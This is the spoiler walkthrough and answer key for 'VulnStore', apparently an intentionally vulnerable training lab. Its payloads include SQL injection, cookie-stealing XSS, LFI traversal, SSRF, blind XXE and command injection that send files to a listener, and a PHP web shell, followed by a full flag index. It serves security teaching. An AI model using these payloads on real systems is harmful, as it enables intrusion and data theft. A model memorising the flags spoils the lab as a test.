# VulnStore — Solutions

> **Spoilers.** This is the full walkthrough and answer key for the demo.
> Do not read it if you want to solve the lab yourself.

All commands assume the hosts entries from the README. Replace `:8080` with
your `PROXY_PORT` if different — the public demo deployment uses `:8090`.

> **Deployment note.** The public deployment uses
> `docker-compose.bridge.yml`. In bridge mode the SSRF target is
> `stock@internal-api:8084/orders#` and OOB callbacks use
> `host.docker.internal:8888` (listener on the Docker host, bound to
> `0.0.0.0:8888`). The host-networking/local compose uses
> `stock@127.0.0.1:8084/orders#` and `127.0.0.1:8888`.

## Checker / hints

The **secure checker** runs at `checker.vulnstore.local:<PROXY_PORT>` and is
separate from the vulnerable app. It stores bcrypt hashes, uses prepared
SQLite statements, CSRF tokens, an API key and per-IP rate limiting.

```bash
# web UI: scoreboard + per-challenge hints
open http://checker.vulnstore.local:8090/

# API (key = CHECKER_API_KEY)
curl -H 'X-API-Key: $CHECKER_API_KEY' \
  -H 'Content-Type: application/json' \
  -d '{"challenge":"sqli1","flag":"FLAG{sqli_union_product}"}' \
  http://checker.vulnstore.local:8090/api/check

curl -H 'X-API-Key: $CHECKER_API_KEY' \
  'http://checker.vulnstore.local:8090/api/hints?challenge=lfi'
```

Challenge IDs: `sqli1`, `sqli2`, `lfi`, `ssrf`, `xxe`, `xxe_blind`, `rce1`,
`rce2`, `recon_ssn`, `idor_address`, `idor_date`.

Hints are progressive (two per challenge) and never contain the final flag.

```
127.0.0.1 vulnstore.local marketing.vulnstore.local admin.vulnstore.local stock.vulnstore.local dev.vulnstore.local
```

---

## 1. Recon / PII leak

Vhost fuzzing or certificate-style wordlists will surface `dev`. The dev API has
no authentication:

```bash
curl 'http://dev.vulnstore.local:8080/api/customers/?customer_id=2'
```

```json
{"id":2,"name":"Morgan Lee","email":"morgan.lee@example.com","tel":"555-0102","ssn":"111-22-3333"}
```

**Answer:** Morgan Lee SSN = `111-22-3333`.

---

## 2. Weak credentials

`admin.vulnstore.local:8080/admin` accepts `admin:admin` and sets the
`mm_token` cookie. Full control of the campaigns.

---

## 3. SQL injection 1 — product page

`GET /product.php?id=` is concatenated into:

```sql
SELECT * FROM products WHERE id = <input> LIMIT 1
```

Quote test:

```bash
curl 'http://vulnstore.local:8080/product.php?id=1%27'
# SQL error: ... near '' LIMIT 1'
```

UNION, 5 columns, column 2 is the product name (`<h1>`):

```bash
curl --get --data-urlencode "id=0 UNION SELECT 1,flag,3,4,5 FROM sqli_one-- -" \
  'http://vulnstore.local:8080/product.php'
```

**Flag:** `FLAG{sqli_union_product}`

---

## 4. SQL injection 2 — returns (blind)

`POST /returns.php`, field `order_number` is numeric and errors are suppressed:

```bash
curl -b cookies.txt -X POST \
  --data-urlencode "order_number=1 AND SLEEP(2)-- -" \
  --data-urlencode "return_reason=1" --data-urlencode "return_info=x" \
  'http://vulnstore.local:8080/returns.php'
```

Baseline ~0.9 s, true ~2.9 s.

Oracle:

```sql
order_number=1 AND IF((<condition>),SLEEP(1),0)-- -
```

The DB user for this endpoint sees a different table:

```sql
SELECT GROUP_CONCAT(table_name) FROM information_schema.tables WHERE table_schema=database();
-- order,sqli_two
SELECT GROUP_CONCAT(flag) FROM sqli_two;
```

**Flag:** `FLAG{sqli_blind_returns}`

A short Python oracle (binary search on `ORD(SUBSTR(...))`) is the fastest way to
extract it; verify any anomalous character with an equality check.

---

## 5. XSS

Reflected:

- Marketing: `http://marketing.vulnstore.local:8080/?error=<script>alert(1)</script>`
- Store search, HTML context: `http://vulnstore.local:8080/search.php?q=<script>alert(1)</script>`
- Store search, JS context (DOM-ish): `/search.php?q=';alert(1);//`
- Product title: `/product.php?id=1&name=</title><script>alert(1)</script>`
- Discount attribute breakout: `/product.php?id=1&discount=" autofocus onfocus="alert(1)`

Stored:

- Order `User-Agent`: place an order (basket → payment) with
  `User-Agent: <script>alert(document.cookie)</script>`, then view
  `/account/order.php?id=<id>`.
- Return information: submit `</textarea><script>alert(1)</script>` in the
  return form, then view `/returns.php?id=<id>&auth=<md5(id)>`.

---

## 6. Open redirect

```bash
curl -i 'http://vulnstore.local:8080/?r=https://example.com'
# 302 Location: https://example.com
```

Second vector: `POST /login.php?redirect_url=https://example.com` with valid
credentials.

---

## 7. CSRF

- `account/settings/password.php` — no CSRF token at all. A forged POST with
  `change_password=...` changes the password.
- `account/settings/email.php` — has `csrf_protect`, but the server validates it
  only if it is present. Remove the field and the update still succeeds:

```bash
curl -b cookies.txt -X POST -d "change_email=attacker@example.com" \
  'http://vulnstore.local:8080/account/settings/email.php'
```

---

## 8. IDOR

- **Basket address:** log in as Alice, add an item, then POST
  `address_id=3` to `/basket.php`. The page renders Morgan Lee's
  `123 Example Street, Springfield 00000` address.
- **Order detail:** `/account/order.php?id=3` has no ownership check.
  Order 3 belongs to Morgan and its date is `2024-01-01 00:00:00`.
- **Address book delete:** `delete_address_id` is not ownership-checked.

```bash
curl -b cookies.txt -X POST -d 'address_id=3' 'http://vulnstore.local:8080/basket.php'
curl -b cookies.txt 'http://vulnstore.local:8080/account/order.php?id=3'
```

---

## 9. LFI

`/product/picture.php?file=` removes `../` once, so `....//` becomes `../`:

```bash
curl 'http://vulnstore.local:8080/product/picture.php?file=....//....//....//....//flag_lfi.txt'
```

**Flag:** `FLAG{lfi_single_pass_bypass}`

(The base directory is `/var/www/html/images/`; four traversals reach `/`.)

---

## 10. SSRF

The stock check validates only that the `server` string contains `stock`. Use the
URL userinfo trick and the `#` fragment to cut the appended path:

```bash
curl -b cookies.txt -X POST \
  --data-urlencode 'product_id=1' \
  --data-urlencode 'server=stock@127.0.0.1:8084/orders#' \
  'http://vulnstore.local:8080/stockcheck.php'
```

Response:

```json
[{"id":"4dbc...","endpoint":"/orders/4dbc..."}, ...]
```

Then fetch an order (customer, address, items, payment):

```bash
curl -b cookies.txt -X POST \
  --data-urlencode 'product_id=1' \
  --data-urlencode 'server=stock@127.0.0.1:8084/orders/5ae19241b4b55a360e677fdd9084c21c#' \
  'http://vulnstore.local:8080/stockcheck.php'
```

Morgan Lee card: `4000000000000002`.

---

## 11. XXE — in-band (stock)

The `?xml` query parameter switches the stock service into XML mode and parses
the body before validating the token. The token is reflected in the error.

```bash
curl -X POST \
  -H 'Content-Type: application/xml' \
  --data-binary '<?xml version="1.0"?>
<!DOCTYPE data [ <!ELEMENT data ANY> <!ENTITY xxe SYSTEM "file:///flag_xxe.txt" > ]>
<data><X-Token>&xxe;</X-Token></data>' \
  'http://stock.vulnstore.local:8080/product/1?xml'
```

**Flag:** `FLAG{stock_inband_xxe}`

---

## 12. XXE — blind (XLSX upload)

XLSX is a ZIP of XML. Put an external parameter entity in
`xl/workbook.xml` (or `sheet1.xml`):

```xml
<!DOCTYPE workbook [<!ENTITY % remote SYSTEM "http://127.0.0.1:8888/evil.dtd">%remote;]>
```

`evil.dtd` on your listener:

```dtd
<!ENTITY % file SYSTEM "php://filter/convert.base64-encode/resource=/flag_xxe_blind.txt">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://127.0.0.1:8888/leak?d=%file;'>">
%eval;
%exfil;
```

Log in (e.g. Alice), upload the XLSX to `/staff.php` with `staff_user=1`, and
watch the listener for `/leak?d=...`; base64-decode it.

**Flag:** `FLAG{xlsx_blind_xxe}`

---

## 13. RCE 1 — marketing campaign code

1. Log in at `admin.vulnstore.local:8080/admin` with `admin:admin`.
2. Edit a campaign and replace the code with:

```php
<?php system($_GET['c']); ?>
```

3. Visit the public campaign (`http://marketing.vulnstore.local:8080/<hash>`)
   with `?c=id`.

**Flag:** `FLAG{marketing_php_code}` (at `/flag_rce1.txt` in the marketing
container).

---

## 14. RCE 2 — PrinceXML command injection

`POST /pdf-generator.php` builds:

```sh
prince -o /tmp/out.pdf "<id>"
```

`$()` / backticks execute. The order lookup casts the id to an integer, so use a
valid order id for your account (Alice owns order 4):

```bash
curl -b cookies.txt -X POST \
  --data-urlencode 'what=order' \
  --data-urlencode 'id=4$(sleep 5)' \
  'http://vulnstore.local:8080/pdf-generator.php'
# ~5s slower than the baseline
```

Exfiltrate:

```bash
python3 -u -m http.server 8888   # on the host
curl -b cookies.txt -X POST \
  --data-urlencode 'what=order' \
  --data-urlencode 'id=4$(php -r '\''echo file_get_contents("http://127.0.0.1:8888/".base64_encode(file_get_contents("/flag_rce2.txt")));'\'')' \
  'http://vulnstore.local:8080/pdf-generator.php'
```

The container image does not ship `curl`; `php` is available, so the callback
uses `php -r` + `file_get_contents`.

The listener logs the base64 flag.

**Flag:** `FLAG{prince_cmd_injection}`

---

## Flag index

| Challenge | Flag |
|---|---|
| SQLi 1 | `FLAG{sqli_union_product}` |
| SQLi 2 (blind) | `FLAG{sqli_blind_returns}` |
| LFI | `FLAG{lfi_single_pass_bypass}` |
| XXE (in-band) | `FLAG{stock_inband_xxe}` |
| XXE (blind) | `FLAG{xlsx_blind_xxe}` |
| RCE 1 | `FLAG{marketing_php_code}` |
| RCE 2 | `FLAG{prince_cmd_injection}` |
| Recon / PII | SSN `111-22-3333` |
